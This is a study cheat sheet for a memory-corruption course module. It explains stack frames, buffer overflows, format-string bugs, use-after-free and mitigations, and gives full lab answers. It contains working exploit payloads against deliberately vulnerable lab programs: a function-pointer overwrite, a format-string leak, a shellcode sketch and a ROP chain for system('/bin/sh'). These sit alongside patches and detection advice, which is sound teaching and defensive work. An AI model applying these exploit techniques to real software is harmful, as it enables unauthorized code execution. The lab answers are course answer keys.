# Module 04 cheat sheet: Memory corruption

> Plain-English notes for [Module 04](../modules/04-memory-corruption/README.md). Read this when you don't have time to reread the module, or when you've forgotten everything. Every important fact, number and lab answer is here, explained simply.
>
> **Spoiler note:** the lab answers (part 4) are written out in full. If you haven't done a lab, try it from its `LAB.md` first.

**Contents**

1. [What this module is about](#1-what-this-module-is-about)
2. [Key terms](#2-key-terms)
3. [Topic by topic](#3-topic-by-topic)
   - [3.1 Mental model: data is code waiting to happen (README §1)](#31-mental-model-data-is-code-waiting-to-happen-readme-1)
   - [3.2 Process memory layout (§2)](#32-process-memory-layout-readme-2)
   - [3.3 The stack frame and the x86-64 calling convention (§3)](#33-the-stack-frame-and-the-x86-64-calling-convention-readme-3)
   - [3.4 Stack buffer overflow (§4)](#34-stack-buffer-overflow-readme-4)
   - [3.5 Shellcode and why NX changed everything (§5)](#35-shellcode-and-why-nx-changed-everything-readme-5)
   - [3.6 Format-string bugs (§6)](#36-format-string-bugs-readme-6)
   - [3.7 Heap exploitation (§7)](#37-heap-exploitation-readme-7)
   - [3.8 Mitigations and how exploits bypass them (§8)](#38-mitigations-and-how-exploits-bypass-them-readme-8)
   - [3.9 Why memory-safe languages matter (§9)](#39-why-memory-safe-languages-matter-readme-9)
   - [3.10 Finding these bugs (§10)](#310-finding-these-bugs-readme-10)
4. [Labs, with full answers](#4-labs-with-full-answers)
5. [Commands to remember](#5-commands-to-remember)
6. [Defense in depth](#6-defense-in-depth)
7. [Common mistakes](#7-common-mistakes)
8. [Interview questions, with short answers](#8-interview-questions-with-short-answers)
9. [If you remember nothing else](#9-if-you-remember-nothing-else)

---

## 1. What this module is about

C and C++ let you put bytes anywhere in memory and trust that *you* got the sizes and lifetimes right. When you don't, the bytes you wrote can become the program the CPU runs. **Memory corruption** is the set of bugs where writing or reading the wrong memory turns "bad input" into "attacker-chosen code, running with your program's privileges."

The bug classes: **stack overflow**, **heap overflow**, **use-after-free**, **double-free**, **format string**, **integer overflow**. They have been the top source of critical security bugs for 30 years, roughly **70% of serious CVEs** at both Microsoft and Google. Even if you write in a memory-safe language, you depend on a mountain of C: the kernel, libc, OpenSSL, image/video codecs, parsers, language runtimes, and the sandboxes around everything else.

This module teaches the mechanics from the stack frame up: how each bug works, how a real exploit defeats each defense ("mitigation"), why those defenses exist, and why the industry is finally moving to memory-safe languages. You write working, deterministic exploits for a **stack overflow**, a **format string** and a **use-after-free**, and patch each.

> **The one big idea:** every exploit is a chain. A **bug** gives you a **primitive** (a way to read or write memory you shouldn't), which you use to overwrite a **control target** (something that decides where the CPU jumps next), to get **code execution**. Mitigations each break one link in that chain; exploits add a step to repair it. You can't win that race bug-by-bug forever on a language that makes the bugs easy. The way out is memory safety plus sandboxing.

**Before this module:** Modules 01 (trust boundaries) and 03. You need to read C and basic x86-64 assembly. Tools: `gcc`/`clang`, `gdb` (ideally `pwndbg`/`gef`), `objdump`, `readelf`, `checksec`, Python 3, optionally `pwntools`, `ltrace`, AFL++.

**These labs target x86-64 Linux.** They build with `-no-pie` and/or run under `setarch -R` so addresses are fixed and the exploits are deterministic. On an Apple Silicon Mac, run them in the repo's x86-64 lab container: `make lab-shell`, then `make test-labs M=04`. For gdb step-through, use a small cloud x86 VM (ptrace under emulation is unreliable). See [00-setup/macos.md](../00-setup/macos.md).

**After this module you should be able to:**
- Describe process memory layout and the x86-64 System V stack frame and calling convention.
- Exploit a stack overflow to overwrite a function pointer (and explain return-address overwrite).
- Explain and exploit a format-string bug as both a read and a write primitive.
- Explain and exploit a use-after-free via glibc tcache reuse.
- Explain heap internals (chunks, bins, tcache), double-free, and integer-overflow-to-overflow.
- Name every major mitigation (NX, canaries, ASLR/PIE, RELRO, FORTIFY, CFI, shadow stack/CET, MTE, PAC) and how exploits bypass it.
- Patch each bug at the source level, build with mitigations, and detect these bugs with sanitizers, fuzzing and SAST.
- Argue when and why to use memory-safe languages.

> **Ethics up front:** every target here is a tiny program *in this repo*, on *your* machine, that deliberately prints its own secret addresses so the labs are deterministic. Writing exploits against software you aren't authorized to test is a crime (CFAA and equivalents) regardless of intent. Practice only on CTFs, deliberately vulnerable targets, and in-scope bug bounties. See part 9.

---

## 2. Key terms

Define each the first time you use it. These recur across the whole module.

| Term | Plain meaning |
|---|---|
| **`rip`** | The instruction pointer: the CPU register holding the address of the next instruction to run. Control it and you control the program. |
| **`rsp` / `rbp`** | Stack pointer (top of the stack) / frame ("base") pointer (bottom of the current function's frame). |
| **Stack** | Scratch memory for function calls: locals, saved registers, return addresses. Grows *down* (toward lower addresses). |
| **Heap** | Memory you request at runtime with `malloc` and release with `free`. Grows *up*. |
| **Buffer** | A fixed-size block of memory, e.g. `char buf[64]`. "Overflow" = writing past its end. |
| **Return address** | The address pushed by `call`, saying where to resume when the function returns. Classic overwrite target. |
| **Function pointer / vtable** | A variable (or table) holding the address of code to call. Overwriting it redirects an indirect call. |
| **GOT (Global Offset Table)** | A writable table of addresses the program uses to call library functions. A classic overwrite target. |
| **Primitive** | A capability a bug hands you: *write-what-where* (write a chosen value to a chosen address), *arbitrary read*, *controlled free*, etc. |
| **Control target** | Something that decides where execution goes: return address, function pointer, GOT entry. |
| **Shellcode** | Raw machine code an attacker injects, classically one that runs `/bin/sh`. |
| **Code reuse** | Jumping to code *already in the program/libc* instead of injecting shellcode (needed once the stack is non-executable). |
| **ret2libc** | Overwrite the return address with a libc function like `system`, and set up its argument. |
| **ROP (Return-Oriented Programming)** | Chaining short existing instruction sequences ("gadgets") that each end in `ret`, to compute anything without injecting code. |
| **Gadget** | A short run of instructions ending in `ret` (or `jmp`/`call`), reused as a building block in ROP/JOP. |
| **Info leak** | A bug that reveals a real memory address, used to defeat ASLR (which otherwise hides addresses). |
| **ASLR** | Address Space Layout Randomization: the OS randomizes where memory regions live each run. |
| **PIE** | Position-Independent Executable: lets ASLR randomize the main program's code too. |
| **NX / DEP / W^X** | No memory page is both writable and executable. Stops running shellcode you wrote to the stack/heap. |
| **Stack canary** | A random value placed before the saved return address; checked on return to catch a linear overflow. |
| **tcache** | glibc's per-thread cache of recently freed chunks, reused LIFO. Makes heap reuse deterministic. |
| **UAF (use-after-free)** | Using a pointer after the memory it points to has been freed. |
| **Chunk** | glibc's unit of heap allocation: a header (size + flags) plus your data. |
| **UB (undefined behavior)** | C operations the standard doesn't define (e.g. signed overflow); the compiler may do anything, including delete your safety check. |
| **Sanitizer** | A build mode (ASan, UBSan, MSan) that instruments code to catch memory bugs at runtime during testing. |
| **Little-endian** | x86-64 stores the lowest byte first: `0x401270` is the bytes `70 12 40 00 00 00 00 00`. |

---

## 3. Topic by topic

In the same order as the module README. Each topic: the idea, how it works, how it breaks, the fix and what it does *not* cover, and how to detect it.

### 3.1 Mental model: data is code waiting to happen (README §1)

**The idea.** The CPU has one program counter (`rip`). It runs whatever bytes `rip` points at, and jumps wherever it's told: by `ret` (to the address on top of the stack), by `call`/`jmp` through a register or memory (indirect calls through function pointers and vtables), and by signals/exceptions. **Memory corruption is the art of controlling one of those jump targets, or the data that decides them.**

**The chain, every exploit follows it:**

```
 bug ──▶ primitive ──▶ control target ──▶ code execution
  │          │              │
  │          │              └ return address / function pointer / GOT entry
  │          └ write-what-where / arbitrary read / controlled free
  └ out-of-bounds write / dangling pointer / uncontrolled format
```

- **Bug:** out-of-bounds write, dangling pointer, uncontrolled format string, integer miscalculation.
- **Primitive:** what the bug lets you do to memory.
- **Control target:** the thing you overwrite to change where the CPU jumps.
- **Code execution:** jump to existing code (ret2libc/ROP), chain gadgets, or run injected shellcode.

Mitigations try to break one link; exploits add a step to repair it (an info leak to beat ASLR, a canary leak to beat the canary, ROP to beat NX). That arms race is the backbone of the whole module.

> **Interview framing.** When asked "how bad is this overflow?", answer *in primitives*: how many bytes, what do they overwrite, do you control the contents, is there an info leak, which mitigations are on? "One NUL byte past a heap buffer" and "attacker-controlled length into a stack buffer next to a function pointer" are worlds apart.

**Everyday analogy.** The CPU is a worker who blindly does whatever the next index card says, and each card ends with "now go read the card at address X." Memory corruption is sneaking your own address onto one of those cards.

### 3.2 Process memory layout (README §2)

**The idea.** A running program's memory is divided into regions, each with its own permissions. Knowing the layout tells you what you can overwrite and what the permissions let you do with it.

```
  high ┌──────────────────────────┐
       │ stack  (grows down ↓)    │  locals, saved rbp/rip, args; per-thread   ← ASLR'd base
       │ ...                      │
       │ mmap region              │  shared libraries (libc), big malloc,       ← ASLR'd base
       │                          │  thread stacks
       │ heap   (grows up ↑)      │  malloc/free                                ← ASLR'd base
       ├──────────────────────────┤
       │ .bss    zero-init globals │  writable
       │ .data   init globals      │  writable
       │ .rodata constants         │  read-only
       │ .text   code              │  read + execute, NOT writable (W^X)
  low  └──────────────────────────┘  0x400000-ish: fixed if -no-pie, ASLR'd if PIE
```

**Key facts:**
- **W^X / NX:** no region is both writable and executable. The stack and heap are `rw-`; `.text` is `r-x`. So you can't just write shellcode to the stack and jump to it — you must first make memory executable, or reuse existing code. This is what forced attackers from shellcode to **code reuse**.
- **ASLR** randomizes the *base* of the stack, heap, mmap/libraries, and (with PIE) the executable, each run. Offsets *within* a region stay fixed, so **one leaked address reveals the whole region** (e.g. leak any libc address and you know where every libc function and gadget is).
- **`-no-pie`** places `.text` at a fixed address (~`0x400000`). The labs use this so `win()` is at a constant address the exploit can hardcode — modeling a situation where you already have an info leak. Real modern binaries are PIE, so real exploits need a leak first.

**Inspect it:** `cat /proc/self/maps`, gdb's `vmmap` (pwndbg/gef), `readelf -l`.

### 3.3 The stack frame and the x86-64 calling convention (README §3)

**The idea.** To exploit stack bugs you must know exactly where things sit in a function's frame and how a call is made. The rules are the **System V AMD64 calling convention** (Linux and macOS).

| Role | Registers |
|---|---|
| Integer/pointer args 1–6 | `rdi, rsi, rdx, rcx, r8, r9` (further args pushed on the stack, right to left) |
| Return value | `rax` (and `rdx` for 128-bit) |
| Callee-saved (the called function must preserve) | `rbx, rbp, r12–r15` |
| Caller-saved (may be clobbered) | `rax, rcx, rdx, rsi, rdi, r8–r11` |
| Stack alignment | 16-byte aligned at the moment of a `call` |

**What a call does:**

```
 caller: (put args 1-6 in registers; push extra args) ; call foo  → pushes return address
 foo:    push rbp ; mov rbp, rsp     → save and set the frame pointer
         sub rsp, N                  → reserve space for locals
         ...
         leave   (= mov rsp,rbp ; pop rbp)   → tear the frame down
         ret                         → pop the return address into rip
```

**One frame, simplified (higher addresses at top, stack grows down):**

```
 high ┌───────────────────────┐
      │ return address (8 B)  │ ◀── classic overwrite target
      │ saved rbp             │
      │ canary (if enabled)   │     sits here, guarding rbp/return address
      │ local: buf[64]        │ ◀── an overflow starts here and writes upward
 low  └───────────────────────┘ rsp
```

**Why it matters for the lab.** Lab 04.1's struct puts a **function pointer right above a 64-byte buffer**. A linear overflow reaches that pointer *first* — before it would reach the canary or the return address. That gives a clean control target that needs no canary bypass. (The canary sits higher up, guarding the saved rbp and return address only.)

### 3.4 Stack buffer overflow (README §4)

#### How it works (§4.1)

**The idea.** A write past the end of a stack array clobbers whatever sits at higher addresses: other locals, the saved frame pointer, the return address, or — in the lab — an adjacent function pointer.

**Everyday analogy.** You have a 64-slot shelf and keep stacking items past slot 64. The overflow lands on the shelf above, which happens to hold the note telling the CPU where to go next.

#### The vulnerable code (§4.2, lab 04.1)

```c
struct record { char buf[64]; void (*handler)(void); };  // handler sits ABOVE buf
...
unsigned int len; fread(&len, 1, 4, stdin);              // attacker-controlled length
char *tmp = malloc(len); fread(tmp, 1, len, stdin);
memcpy(r.buf, tmp, got);                                 // BUG: got (= bytes read) can exceed 64
r.handler();                                             // indirect call through the pointer
```

The program reads a 4-byte length, then copies that many bytes into a 64-byte buffer with **no bound check**. Copy 72 bytes and the last 8 land exactly on `handler`.

#### The exploit (§4.3)

```
payload = p32(72) + b"A"*64 + p64(&win)   # 4-byte length, 64 fill bytes, 8-byte pointer
```

Real output:

```
[*] win() = 0x401270
[read_record] read 72 bytes; handler = 0x401270
[win] control-flow hijacked ...
WIN
EXPLOIT SUCCEEDED
```

Deterministic because `-no-pie` fixes `&win`, which the program prints (standing in for an info leak). To overwrite the **return address** instead, you'd fill past `buf`, the canary and the saved rbp — and with the canary on you'd have to leak and replace it first.

#### The patch and why it works (§4.4)

```c
if (len > sizeof r.buf) return;   // reject over-long records
fread(r.buf, 1, len, stdin);      // bounded: never copies more than 64
```

The overflow can't happen, so no control target is ever reached. The patched binary *also* compiles in independent mitigations (canary, PIE, RELRO, FORTIFY) as defense in depth — see §3.8.

#### Finding the offset in real life (§4.5)

You don't always know the buffer size. Use a **cyclic De Bruijn pattern** where every 4- or 8-byte window is unique: `pwn cyclic 200 > in`, crash the program, read the faulting value out of the crash, then `pwn cyclic -l 0x6161...` tells you the byte offset. Or read the disassembly for where the buffer sits relative to `rbp`.

#### Watching the hijack in gdb (§4.6)

Make the abstract concrete. Set a breakpoint *before* the vulnerable write, inspect the target, step past the write, inspect again:

```
$ gcc -O0 -g -fno-stack-protector -no-pie -o vuln vulnerable/vuln.c
$ gdb -q ./vuln
(gdb) break read_record
(gdb) run < <(python3 -c 'import struct,sys; sys.stdout.buffer.write(struct.pack("<I",72)+b"A"*64+struct.pack("<Q",0x401270))')
(gdb) print &r.buf        # buf at offset 0
(gdb) print &r.handler    # handler at offset 64 → 64 bytes to reach it
(gdb) p (void*)r.handler  # before the copy: normal_handler
(gdb) next                # step over the memcpy
(gdb) p (void*)r.handler  # after: 0x401270 == &win  ← overwritten
(gdb) x/i r.handler       # the instruction we're about to call
(gdb) stepi               # step into win()
```

This breakpoint-before / inspect / step / inspect loop is how you develop and debug *every* memory-corruption exploit. `x/s`, `x/i`, `info registers rip` and `vmmap` are your microscope.

#### A minimal ROP chain, as a concept (§4.7)

When there's no handy `win()` and NX is on, you build the call out of gadgets. To run `system("/bin/sh")` on x86-64 you need `rdi` (the first-argument register) to point at `"/bin/sh"`, then return into `system`:

```
 stack after the overflow (each line is 8 bytes, consumed by successive `ret`s):
   [ saved rip ] → address of a `pop rdi; ret` gadget
   [ +8        ] → address of the string "/bin/sh"
   [ +16       ] → address of a bare `ret`        (16-byte stack-alignment pad)
   [ +24       ] → address of system
 execution: pop rdi;ret loads rdi=&"/bin/sh", then ret → system reads rdi.
```

Find gadgets with `ROPgadget --binary ./bin` or `ropper`; pwntools' `ROP(elf)` builds the chain for you. On a PIE binary with ASLR you first need an info leak to rebase every gadget and string. **The alignment `ret` matters:** glibc's `system` uses the `movaps` instruction, which faults on a misaligned stack — a classic "my chain is right but it still crashes" gotcha.

### 3.5 Shellcode and why NX changed everything (README §5)

**The old way.** Write machine code ("shellcode", e.g. a 23-byte `execve("/bin/sh")`) into the buffer and overwrite the return address to jump to it on the stack. Example shape (not run in the labs):

```asm
; execve("/bin/sh", NULL, NULL) on x86-64
xor esi, esi ; xor edx, edx
mov rbx, 0x68732f6e69622f ; "/bin/sh\0" ; push rbx ; mov rdi, rsp
mov al, 59 ; syscall
```

**What NX/DEP changed.** Marking the stack non-executable means jumping to stack shellcode now *faults*. Attackers moved to **code reuse**:
- **ret2libc:** return into `system`, with `rdi` set to a `"/bin/sh"` pointer (needs a `pop rdi; ret` gadget).
- **ROP:** chain gadgets ending in `ret` to do arbitrary work — e.g. set up and call `mprotect` to make a region executable, *then* run shellcode.
- **JOP/COP:** jump/call-oriented variants for when `ret` is constrained.

**Shellcode still matters** where W^X isn't enforced: JIT engines (JavaScript, JVM, LuaJIT — they generate code at runtime into writable-then-executable pages), some embedded systems, and after a ROP chain re-enables execution.

### 3.6 Format-string bugs (README §6)

#### How it works (§6.1)

**The idea.** `printf(user)` makes *user input the format string*. Conversion specifiers (`%x`, `%s`, `%n`, …) then read and write the process's memory through the argument-passing mechanism. The function was called with only one real argument (the format), so every extra specifier reads whatever happens to sit in the next argument slot — registers, then the stack, where the user's own buffer lives.

| Specifier | Effect | Primitive |
|---|---|---|
| `%p`, `%x` | print the next arg slot | read + locate yourself |
| `%s` | treat the next slot as `char*` and print the string there | arbitrary read (if you control the slot) |
| `%7$p` | print the 7th slot (positional) | read a chosen slot |
| `%n` | write "characters printed so far" to the `int*` in the next slot | arbitrary write |
| `%100c%n` | pad output to control the number written | controlled write |

On x86-64 the first specifiers consume the register args `rsi, rdx, rcx, r8, r9` (the format itself is in `rdi`), then they walk up the stack.

#### The read primitive (§6.2, lab 04.2)

```
# specifier FIRST (the address has NUL bytes, which must come last), address appended at an aligned slot
payload = b"%7$s" + b"...."(pad to 8) + p64(secret_addr)
→ leaks "S3CR3T-canary-..."
```

The exploit plants the secret's address in its own buffer and points a positional `%N$s` at the slot that address lands in.

#### The write primitive, as a concept (§6.3)

To write value V to address A: put A on the stack (in your buffer), print V characters, then `%k$n` where slot k holds A. For 64-bit targets, split into `%hn` (16-bit) writes to keep the character count small, and aim at a **GOT entry** or a saved return address. This turns a "harmless" logging bug into arbitrary code execution.

#### The patch and why it works (§6.4)

```c
printf("%s", line);   // constant format; data is an argument
```

Now the format is a fixed literal the *programmer* wrote. No user byte is ever a conversion; user data only flows through `%s` and is printed verbatim.

- Also build with `-D_FORTIFY_SOURCE=2` (rejects `%n` in a writable-memory format at runtime) and `-Werror=format-security` (compile-time error on a non-literal format). The vulnerable build emits exactly this warning.
- **What it does NOT cover:** formats that are *partly* attacker-controlled but still passed as the format (`printf(prefix_plus_user)`), or logging frameworks fed untrusted templates. The rule is absolute and language-wide: the format/template is *always* programmer-controlled — `printf`, `syslog`, `err`, `NSLog`, Python's old `%`/`str.format` on untrusted templates, etc.

**Detect it:** `-Wformat -Wformat-security -Werror=format-security` at build time; Semgrep/CodeQL rules for non-literal format arguments; FORTIFY abort messages / crashes inside `vfprintf` at runtime.

### 3.7 Heap exploitation (README §7)

#### The glibc allocator in one page (§7.1)

`malloc` returns **chunks**; freed chunks go on free lists ("bins") to be reused. Reuse order:

```
 tcache   per-thread, per size class (0x20..0x410), up to 7 chunks, LIFO  ← first choice (glibc ≥ 2.26)
 fastbins per size class, LIFO, single-linked
 unsorted a staging list for recently freed larger chunks
 small/large bins   size-segregated, double-linked
 top chunk / mmap   fresh memory
```

A chunk header holds its **size** with flags in the low bits (including `PREV_INUSE`); a *free* chunk reuses its own data area to store free-list pointers. This **metadata-in-band** design is exactly why heap overflows are so powerful: overflowing one chunk corrupts the *next* chunk's header or free-list pointers.

#### Use-after-free (§7.2, lab 04.3)

- **Bug:** free an object, keep the pointer, use it.
- **Primitive:** the freed chunk is handed back by the next same-size `malloc`, so *attacker data now backs the stale object*.
- **Target:** a function pointer / vtable inside the object.

```c
free(s);               // s still points at the freed chunk (DANGLING — not set to NULL)
... attacker: p = malloc(sizeof *s); p->greet = &win; ...
s->greet(s);           // calls win() through the reclaimed chunk
```

Deterministic via **tcache LIFO**: `free(C)` then `malloc(same size)` returns `C`, with no heap grooming or races.

**Patch:** `free(s); s = NULL;` *and* remove the callable pointer from the object (dispatch by an integer `kind` instead). Fix the dangling pointer *and* remove the target.

#### Other heap bug classes (§7.3)

| Bug | Mechanism | Primitive |
|---|---|---|
| **Heap overflow** | write past a chunk | corrupt the next chunk's size/pointers → overlapping chunks, arbitrary write |
| **Double free** | free the same chunk twice | free list points to a live chunk → later allocate it twice; glibc tcache *key* catches simple cases |
| **tcache poisoning** | overwrite a freed chunk's `next` pointer | `malloc` returns an arbitrary address (safe-linking mangles `next` since glibc 2.32) |
| **House of \*** | abuse specific allocator invariants | arbitrary write/alloc (House of Spirit, Force, Einherjar, Orange…) |
| **Type confusion** | treat an object as the wrong type | fields reinterpreted; vtable control (huge in browsers) |

#### Integer bugs that become memory bugs (§7.4)

Integer mistakes are a leading *root cause* of overflows:

```c
int len = get_len();          // attacker sends negative or huge
char *p = malloc(len + 1);    // len+1 wraps to small/0; malloc too small
memcpy(p, src, len);          // memcpy treats len as size_t → huge copy → overflow
```

- **Overflow/wrap:** `len + 1` wraps to 0; `count * size` overflows. Use `calloc`/`reallocarray`, or check.
- **Signed/unsigned confusion:** a negative `int` length becomes a huge `size_t`.
- **Truncation:** assigning a 64-bit length into a 32-bit field loses the high bits.

Signed overflow is **undefined behavior**, so the compiler may *delete* your hand-written `if (x + 1 < x)` check. Use `-fsanitize=integer`/UBSan, `__builtin_add_overflow`, and consistent size types.

### 3.8 Mitigations and how exploits bypass them (README §8)

Each mitigation breaks one link in the chain; exploits add a step to repair it.

```
 bug ─▶ primitive ─▶ control target ─▶ execution
                          │                 ├─ NX/DEP ....... blocks stack shellcode → ROP/ret2libc
                          │                 ├─ CFI/CET ...... restricts indirect-call/ret targets
                          ├─ ASLR/PIE ...... randomizes addresses → need an info leak
                          ├─ RELRO ......... GOT read-only → pick another target
                          └─ stack canary .. detects return-addr overwrite → leak it / go around it
          FORTIFY/bounds . catch known-size overflows at compile/run time
 memory-safe language / sanitizers / hardened allocator .. remove or detect the bug class
```

| Mitigation | What it does | How it's bypassed | Flag |
|---|---|---|---|
| **NX / DEP / W^X** | no writable+executable memory; stack/heap non-exec | code reuse: ret2libc, ROP, JOP | default; `-z noexecstack` |
| **Stack canary** | random value before saved rbp/rip, checked on return | leak it then rewrite the same value; overwrite a target *before* it (the lab's function pointer); skip over it with an arbitrary write | `-fstack-protector-strong` |
| **ASLR** | randomize stack/heap/mmap/lib base | info leak of any address in a region; partial overwrite of low bytes; low entropy on 32-bit; non-PIE binaries have a fixed base | kernel `randomize_va_space=2` |
| **PIE** | randomize the executable's base too | leak a code pointer | `-fPIE -pie` |
| **RELRO (full)** | GOT resolved at startup, then read-only | target other writable pointers (function pointers, vtables; `__free_hook` removed in glibc 2.34) | `-Wl,-z,relro,-z,now` |
| **FORTIFY_SOURCE** | compile/run-time bounds checks on known-size libc calls; blocks `%n` in writable formats | sizes not known at compile time; non-libc copies | `-D_FORTIFY_SOURCE=2/3` |
| **CFI (Control-Flow Integrity)** | indirect calls must target a function of a valid signature | data-only attacks; allowed-but-wrong targets; coarse-CFI gaps | clang `-fsanitize=cfi`; Windows CFG |
| **Shadow stack / CET** | hardware second copy of return addresses (`IBT` for indirect-branch targets) | very strong vs ROP; attackers shift to JOP/data-only; needs HW+OS+toolchain | Intel CET / `-fcf-protection` |
| **MTE (Memory Tagging)** | ARMv8.5 tags pointers and memory; mismatch faults, catching overflow and UAF | 4-bit tags → ~1/16 chance to guess; sync vs async modes | ARM; Android adopting |
| **Hardened allocators** | detect double-free, some overflow/UAF; randomize; guard pages | not all bugs; performance budget | Scudo, hardened_malloc, GWP-ASan |
| **Pointer authentication (PAC)** | ARMv8.3 signs pointers (return addresses, function pointers) with a key | signing gadgets; leaks of signed pointers | Apple arm64e |

**The arms race, in one line:** NX → ROP; ASLR → info leaks; canaries → leaks and non-linear writes; RELRO → other targets; ROP → CFI/CET → data-only and JOP. The defender must stop *every* path; the attacker needs *one*. That asymmetry is the core argument for memory safety.

### 3.9 Why memory-safe languages matter (README §9)

**The fact:** ~70% of serious vulnerabilities in large C/C++ codebases (Microsoft, Chrome, Android) are memory-safety bugs. Mitigations reduce *exploitability* but don't remove the bugs, and each has a bypass. Memory-safe languages remove whole classes:

- **Rust:** ownership and borrow checking prevent use-after-free, double-free and data races *at compile time*; bounds-checked indexing prevents overflows at runtime; `unsafe` blocks isolate the small code that opts out (audit those).
- **Go, Java, C#, Swift, Python, JavaScript:** garbage collection removes UAF/double-free; bounds checking removes overflows (at some runtime cost).

**Policy momentum:** CISA/NSA "memory safe by design" guidance; the US ONCD report urging migration; Android data showing new Rust code has dramatically fewer memory bugs; Chrome and Microsoft adopting Rust for new components.

> **In production, highest-leverage moves for a big C/C++ codebase:** (1) turn on all build-time mitigations and `-Werror` for the dangerous warnings; (2) fuzz every untrusted-input parser with ASan in CI; (3) rewrite the riskiest components (new ones first) in Rust behind a stable interface. When reviewing C/C++, treat every length, index, lifetime and format string as a suspect.

### 3.10 Finding these bugs (README §10)

| Technique | Finds | Notes |
|---|---|---|
| **AddressSanitizer (ASan)** | overflows (stack/heap/global), UAF, double-free, leaks | compile-time instrumentation; ~2× slowdown; precise reports; use in tests/fuzzing, not prod |
| **MemorySanitizer (MSan)** | use of uninitialized memory | needs instrumented dependencies |
| **UBSan** | integer overflow, bad shifts, misaligned access, more | `-fsanitize=undefined` |
| **Valgrind/memcheck** | UAF, overflow, leaks | no recompile; ~20× slowdown |
| **Fuzzing (libFuzzer, AFL++)** | reachable crashes on untrusted input | combine with ASan; the single best technique for parsers |
| **Static analysis (SAST)** | some overflow/UAF/format patterns | clang-tidy, CodeQL, Coverity, Semgrep; expect false positives |
| **checksec / build audits** | missing mitigations in binaries | gate in CI |
| **Manual review** | logic, lengths, lifetimes, trust boundaries | irreplaceable for complex invariants |

**A good C/C++ CI pipeline:** build with hardening flags and `-Werror=format-security`; run unit tests under ASan+UBSan; continuously fuzz parsers with ASan; run CodeQL/Semgrep; run `checksec` on release artifacts and fail if a mitigation is missing.

---

## 4. Labs, with full answers

Run all three from the repo root inside the x86-64 container: `make lab-shell`, then `make test-labs M=04`. Each lab follows the same shape: exploit the `vulnerable/` build, fix it, and `bash test.sh` checks that **the exploit succeeds against `vulnerable/` and fails against `patched/`**. All are deterministic in the container (`-no-pie` and/or `setarch -R`).

> **Note on the outputs below.** These labs are x86-64 Linux + glibc. They do **not** run on this Apple Silicon (ARM64) Mac: there is no `setarch`, and the system `gcc` is clang, which rejects the GNU `-Wl,-z,relro,-z,now` linker flags. Every number and line of output quoted below is the **real output recorded in each lab's `SOLUTION.md`** (captured by the author in the x86-64 container), not invented here.

### Lab 04.1: Stack overflow → function-pointer overwrite → win()

[LAB.md](../modules/04-memory-corruption/labs/stack-overflow/LAB.md) · [SOLUTION.md](../modules/04-memory-corruption/labs/stack-overflow/SOLUTION.md) · Medium · 2–3 h · folder `modules/04-memory-corruption/labs/stack-overflow`

**Goal:** overflow a 64-byte stack buffer to overwrite an adjacent function pointer in a struct, redirecting execution to `win()` — a function the program never calls. Then patch (bounds check) and rebuild with mitigations and watch it fail.

**The bug (file + line).** `vulnerable/vuln.c`, in `read_record()`: it reads a 4-byte little-endian length, then `memcpy(r.buf, tmp, got)` where `got` is the number of bytes read and **has no bound check against `sizeof r.buf` (64)**. The struct is `struct record { char buf[64]; void (*handler)(void); }`, so `handler` sits immediately *above* `buf`. The overflow writes upward from `buf[0]` straight into `handler`. The program then calls `r.handler()`.

```
 high ┌───────────────────────┐
      │ saved return address  │   (a canary would guard here)
      │ saved rbp             │
      │ r.handler (8 bytes)   │ ◀── overwrite target (&win)
      │ r.buf[63..0]          │ ◀── overflow starts at buf[0], writes upward
 low  └───────────────────────┘
```

**Why the function pointer, not the return address?** It sits right after the buffer and is called *before* the function returns, so you reach it without defeating the stack canary (which sits higher, guarding the return address). Cleanest possible control-flow hijack.

**The attack, step by step:**
1. Build and run normally: `gcc -O0 -g -fno-stack-protector -no-pie -o /tmp/vuln vulnerable/vuln.c`, then `printf '\x04\x00\x00\x00AAAA' | /tmp/vuln`. Real output:
   ```
   [main] win() is at 0x401270
   [read_record] read 4 bytes; handler = 0x401256
   [handler] record processed normally
   [main] done
   ```
   `win()` is at the fixed address `0x401270`; the normal handler is `0x401256`. That printed `win()` address is the "info leak."
2. **The offset:** buffer is 64 bytes, `handler` is immediately after, so the payload is **64 filler bytes then the 8-byte address**, and the length prefix is `64 + 8 = 72`.
3. **Fire it:** `python3 exploit/exploit.py /tmp/vuln`. The payload is `struct.pack("<I", 72) + b"A"*64 + struct.pack("<Q", win_addr)`. Real output:
   ```
   [*] win() = 0x401270
   [read_record] read 72 bytes; handler = 0x401270
   [win] control-flow hijacked: this function was never supposed to run
   WIN
   SHELL_UID=0
   EXPLOIT SUCCEEDED: reached win() by overwriting the function pointer
   ```
   `handler` is now `0x401270` (= `&win`). `r.handler()` jumped into `win()`, which printed `WIN` and even launched a shell (`SHELL_UID=0`).

**Why the trailing zero bytes don't truncate the copy:** the record is **length-prefixed**, not NUL-terminated. The program copies exactly `len` bytes regardless of content. (A `strcpy`-based overflow would stop at the first NUL in the address — hence those need different tricks.)

**The fix (`patched/vuln.c`):**
```c
if (len > sizeof r.buf) { fprintf(stderr, "... too long ...\n"); return; }  // reject over-long
size_t got = fread(r.buf, 1, len, stdin);   // bounded by len <= 64
```
No write ever exceeds 64 bytes, so `handler` is never touched. The patched build also turns on independent mitigations: `-fstack-protector-strong -D_FORTIFY_SOURCE=2 -fPIE -pie -Wl,-z,relro,-z,now`. You can *see* ASLR work: the patched (PIE) binary prints a *different* `win()` address each run (e.g. `0x56302cc8d360` on the probe run vs `0x557163aba360` on the exploit run) — a hardcoded address couldn't possibly hit.

**What the fix does NOT cover:** logic bugs, overflows the compiler can't bound-check, and the fact that each mitigation is bypassable (canary leaks, ASLR leaks, partial overwrites). The real fix is memory safety.

**A stack canary is on in the patched build — would it have stopped *this* exploit alone?** No. The canary guards the saved return address, which sits *above* the function pointer. This exploit overwrites only the function pointer and fires via `r.handler()` *before* any `ret`, so the canary is never checked. That's precisely why the source bounds-check is the essential fix.

**Detection:** require the hardening flags + `-Wall -Wextra -Werror=format-security` in CI and run `checksec` on artifacts; build a parallel ASan binary and fuzz the parser (ASan turns the overflow into an immediate located crash); in prod watch for `__stack_chk_fail`, glibc `*** buffer overflow detected ***`, repeated SIGSEGVs at one site, and CFI/CET violations.

**What test.sh checks:** builds the vulnerable binary (canary off, no-PIE) and the patched one (all mitigations), prints a `checksec`-ish summary (NX / PIE / canary for each), runs the exploit on the vulnerable build under `setarch -R` (must exit 0 = succeeded) and on the patched build (must print `EXPLOIT FAILED`). Recorded result: **PASS**. The patched run refuses the over-long record *and* shows `canary: yes` / `type: PIE`.

### Lab 04.2: Format-string information leak

